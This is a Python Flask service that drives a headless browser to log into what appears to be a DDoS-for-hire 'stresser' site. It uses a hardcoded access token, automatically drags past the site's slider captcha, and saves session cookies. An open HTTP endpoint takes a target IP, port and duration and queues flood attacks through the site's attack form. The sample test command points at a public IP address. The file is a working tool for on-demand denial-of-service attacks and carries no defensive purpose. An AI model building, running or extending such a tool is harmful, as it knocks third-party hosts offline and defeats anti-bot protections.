from flask import Flask, request, jsonify
from selenium import webdriver
from selenium.webdriver.chrome.service import Service
from selenium.webdriver.chrome.options import Options
from selenium.webdriver.common.by import By
from selenium.webdriver.common.action_chains import ActionChains
from selenium.webdriver.support.ui import WebDriverWait
from selenium.webdriver.support import expected_conditions as EC
import time
import threading
import queue
import sys
import os
import subprocess
import pickle
import random

app = Flask(__name__)
task_queue = queue.Queue()

# ==================== CONFIGURATION ====================
BASE_URL = "https://satellitestress.st"
ACCESS_TOKEN = "ab6488e5e0fe2ef42f96b5a90c4fdd0d744372ea94b44ab5f954e45dfec4267a"
# ==================== END CONFIGURATION ====================

driver = None

def get_chromedriver_path():
    """Find chromedriver path"""
    paths = [
        "/usr/bin/chromedriver",
        "/usr/local/bin/chromedriver",
        "/usr/lib/chromium-browser/chromedriver",
        "/snap/bin/chromedriver"
    ]
    
    for path in paths:
        if os.path.exists(path):
            return path
    
    # Try which command
    try:
        result = subprocess.run(["which", "chromedriver"], capture_output=True, text=True)
        if result.stdout.strip():
            return result.stdout.strip()
    except:
        pass
    
    return None

def setup_browser():
    """Setup Chrome browser"""
    chromedriver = get_chromedriver_path()
    if not chromedriver:
        print("[-] ChromeDriver not found! Installing...")
        subprocess.run(["sudo", "apt", "install", "-y", "chromium-chromedriver"], check=False)
        chromedriver = get_chromedriver_path()
    
    if not chromedriver:
        print("[-] Could not find ChromeDriver")
        return None
    
    print(f"[+] ChromeDriver: {chromedriver}")
    
    chrome_options = Options()
    chrome_options.add_argument("--headless=new")
    chrome_options.add_argument("--no-sandbox")
    chrome_options.add_argument("--disable-dev-shm-usage")
    chrome_options.add_argument("--window-size=1920,1080")
    chrome_options.add_argument("--disable-gpu")
    chrome_options.add_argument("--remote-debugging-port=9222")
    
    service = Service(chromedriver)
    driver = webdriver.Chrome(service=service, options=chrome_options)
    return driver

def solve_drag_captcha():
    """Solve drag captcha automatically"""
    print("[*] Solving drag captcha...")
    time.sleep(3)
    
    try:
        # Try to find slider by various methods
        slider = None
        slider_selectors = [
            "div[class*='slider']",
            "div[class*='drag']", 
            "div[class*='handle']",
            "span[class*='slide']",
            "div[role='slider']",
            ".geetest_slider_button",
            "div[class*='captcha'] div[class*='btn']",
            "div[class*='verify'] div[class*='btn']"
        ]
        
        for selector in slider_selectors:
            try:
                slider = driver.find_element(By.CSS_SELECTOR, selector)
                print(f"[+] Found slider: {selector}")
                break
            except:
                continue
        
        if slider:
            # Get track width
            track_width = 300
            track_selectors = [
                "div[class*='track']",
                "div[class*='bg']",
                "div[class*='gap']",
                "div[class*='slider-track']"
            ]
            
            for selector in track_selectors:
                try:
                    track = driver.find_element(By.CSS_SELECTOR, selector)
                    track_width = track.size['width']
                    print(f"[*] Track width: {track_width}px")
                    break
                except:
                    continue
            
            # Calculate distance (85-95% of track)
            distance = int(track_width * 0.9)
            print(f"[*] Dragging {distance}px")
            
            # Smooth drag
            action = ActionChains(driver)
            action.click_and_hold(slider)
            
            steps = 20
            step_distance = distance / steps
            for i in range(steps):
                action.move_by_offset(step_distance, 0)
                time.sleep(0.02)
            
            action.release().perform()
            print("[+] Slider dragged")
            time.sleep(2)
            return True
        else:
            print("[!] No slider found")
            return True
            
    except Exception as e:
        print(f"[-] Drag captcha error: {e}")
        return False

def manual_login_with_captcha():
    """Manual login with visible browser"""
    global driver
    print("\n" + "="*60)
    print("⚠️ MANUAL LOGIN REQUIRED ⚠️")
    print("Opening browser window...")
    print("Please solve the drag captcha manually")
    print("="*60)
    
    if driver:
        driver.quit()
    
    chromedriver = get_chromedriver_path()
    chrome_options = Options()
    chrome_options.add_argument("--no-sandbox")
    chrome_options.add_argument("--disable-dev-shm-usage")
    chrome_options.add_argument("--window-size=1280,720")
    
    service = Service(chromedriver)
    driver = webdriver.Chrome(service=service, options=chrome_options)
    
    driver.get(f"{BASE_URL}/auth")
    time.sleep(5)
    
    # Enter token
    try:
        token_input = driver.find_element(By.ID, "accessKey")
        token_input.send_keys(ACCESS_TOKEN)
        print("[+] Token entered")
    except:
        token_input = driver.find_element(By.NAME, "accessKey")
        token_input.send_keys(ACCESS_TOKEN)
        print("[+] Token entered (by name)")
    
    time.sleep(1)
    
    # Click login
    try:
        login_btn = driver.find_element(By.ID, "loginSubmitBtn")
        login_btn.click()
    except:
        login_btn = driver.find_element(By.XPATH, "//button[contains(text(), 'Login')]")
        login_btn.click()
    
    print("[+] Login clicked - Please solve the drag captcha")
    
    input("\nPress ENTER after you have solved the captcha...")
    
    # Save cookies
    try:
        with open("cookies.pkl", "wb") as f:
            pickle.dump(driver.get_cookies(), f)
        print("[+] Cookies saved!")
    except:
        pass
    
    time.sleep(3)
    return True

def init_session():
    """Initialize session"""
    global driver
    print("[*] Initializing Session...")
    
    # Try to load cookies first
    if os.path.exists("cookies.pkl"):
        print("[*] Loading saved cookies...")
        driver = setup_browser()
        if driver:
            try:
                driver.get(f"{BASE_URL}/dashboard")
                with open("cookies.pkl", "rb") as f:
                    cookies = pickle.load(f)
                    for cookie in cookies:
                        driver.add_cookie(cookie)
                driver.refresh()
                time.sleep(3)
                
                if "dashboard" in driver.current_url:
                    print("[+] Session restored from cookies!")
                    return True
            except:
                pass
    
    # Fresh login
    if not driver:
        driver = setup_browser()
    
    if not driver:
        print("[!] Headless mode failed, trying manual mode...")
        return manual_login_with_captcha()
    
    try:
        print(f"[*] Loading {BASE_URL}/auth")
        driver.get(f"{BASE_URL}/auth")
        time.sleep(5)
        
        # Enter token
        try:
            token_input = WebDriverWait(driver, 10).until(
                EC.presence_of_element_located((By.ID, "accessKey"))
            )
            token_input.clear()
            token_input.send_keys(ACCESS_TOKEN)
            print("[+] Token entered")
        except:
            token_input = driver.find_element(By.NAME, "accessKey")
            token_input.send_keys(ACCESS_TOKEN)
            print("[+] Token entered")
        
        time.sleep(2)
        
        # Click login
        try:
            login_btn = driver.find_element(By.ID, "loginSubmitBtn")
            login_btn.click()
        except:
            login_btn = driver.find_element(By.XPATH, "//button[contains(text(), 'Login')]")
            login_btn.click()
        
        print("[+] Login clicked")
        time.sleep(3)
        
        # Try to solve captcha
        solve_drag_captcha()
        
        time.sleep(5)
        
        # Check if login successful
        driver.get(f"{BASE_URL}/dashboard")
        time.sleep(5)
        
        if "dashboard" in driver.current_url:
            print("[+] Login successful!")
            # Save cookies
            with open("cookies.pkl", "wb") as f:
                pickle.dump(driver.get_cookies(), f)
            return True
        else:
            print("[!] Login failed, trying manual mode...")
            return manual_login_with_captcha()
        
    except Exception as e:
        print(f"[-] Init Error: {e}")
        print("[!] Trying manual mode...")
        return manual_login_with_captcha()

def launch_attack(target_ip, target_port, duration):
    """Launch attack"""
    print(f"\n[→] Attacking {target_ip}:{target_port} for {duration}s")
    
    try:
        driver.get(f"{BASE_URL}/attack-hub")
        time.sleep(5)
        
        # Find and fill IP
        ip_input = WebDriverWait(driver, 10).until(
            EC.presence_of_element_located((By.CSS_SELECTOR, "input[placeholder='127.0.0.1']"))
        )
        ip_input.clear()
        ip_input.send_keys(target_ip)
        print(f"[+] IP: {target_ip}")
        time.sleep(1)
        
        # Find and fill port
        port_input = driver.find_element(By.CSS_SELECTOR, "input[type='number']")
        port_input.clear()
        port_input.send_keys(str(target_port))
        print(f"[+] Port: {target_port}")
        time.sleep(1)
        
        # Set duration
        duration_inputs = driver.find_elements(By.CSS_SELECTOR, "input[type='number']")
        if len(duration_inputs) > 1:
            duration_inputs[1].clear()
            duration_inputs[1].send_keys(str(duration))
            print(f"[+] Duration: {duration}s")
        
        # Click launch
        launch_btn = driver.find_element(By.CSS_SELECTOR, "button.panel-btn.accent")
        launch_btn.click()
        
        print(f"[✓] Attack launched!")
        return True
        
    except Exception as e:
        print(f"[-] Attack Error: {e}")
        return False

def worker():
    """Background worker"""
    while True:
        task = task_queue.get()
        if task is None:
            break
        
        target_ip, target_port, total_time = task
        
        print("\n" + "="*60)
        print(f"NEW ATTACK TASK")
        print(f"Target: {target_ip}:{target_port}")
        print(f"Duration: {total_time} seconds")
        print("="*60)
        
        try:
            success = launch_attack(target_ip, target_port, total_time)
            if success:
                print(f"[✓] Attack completed!")
            else:
                print(f"[-] Attack failed!")
        except Exception as e:
            print(f"[-] Worker Error: {e}")
        
        task_queue.task_done()

@app.route('/api', methods=['GET'])
def api_handler():
    ip = request.args.get('ip')
    port = request.args.get('port')
    requested_time = request.args.get('time')
    
    if not ip or not port or not requested_time:
        return jsonify({"error": "Use: ?ip=X&port=Y&time=Z"}), 400
    
    try:
        port = int(port)
        duration = int(requested_time)
    except ValueError:
        return jsonify({"error": "Port and Time must be numbers"}), 400
    
    if duration < 10:
        return jsonify({"error": "Minimum time is 10 seconds"}), 400
    if duration > 400:
        return jsonify({"error": "Maximum time is 400 seconds"}), 400
    
    task_queue.put((ip, port, duration))
    
    print(f"[+] Queued: {ip}:{port} for {duration}s")
    
    return jsonify({
        "status": "queued",
        "message": "Attack added",
        "ip": ip,
        "port": port,
        "duration": duration,
        "queue_position": task_queue.qsize()
    })

@app.route('/health', methods=['GET'])
def health():
    return jsonify({"status": "healthy", "queue_size": task_queue.qsize()})

if __name__ == "__main__":
    print("="*60)
    print("SATELLITESTRESS API - COMPLETE VERSION")
    print("="*60)
    print(f"Website: {BASE_URL}")
    print("="*60)
    
    # Install chrome if needed
    print("[*] Checking dependencies...")
    subprocess.run(["sudo", "apt", "update"], capture_output=True)
    subprocess.run(["sudo", "apt", "install", "-y", "chromium-browser", "chromium-chromedriver"], capture_output=True)
    
    if not init_session():
        print("[-] Failed to initialize")
        print("[!] Run: sudo apt install -y chromium-browser chromium-chromedriver")
        sys.exit(1)
    
    threading.Thread(target=worker, daemon=True).start()
    
    print("\n[+] API READY on port 5001")
    print("\n📡 TEST:")
    print("   curl 'http://localhost:5001/api?ip=104.29.138.132&port=80&time=60'")
    print("\n📊 Check Health:")
    print("   curl 'http://localhost:5001/health'")
    print("\n" + "="*60)
    
    app.run(host='0.0.0.0', port=5001, debug=False)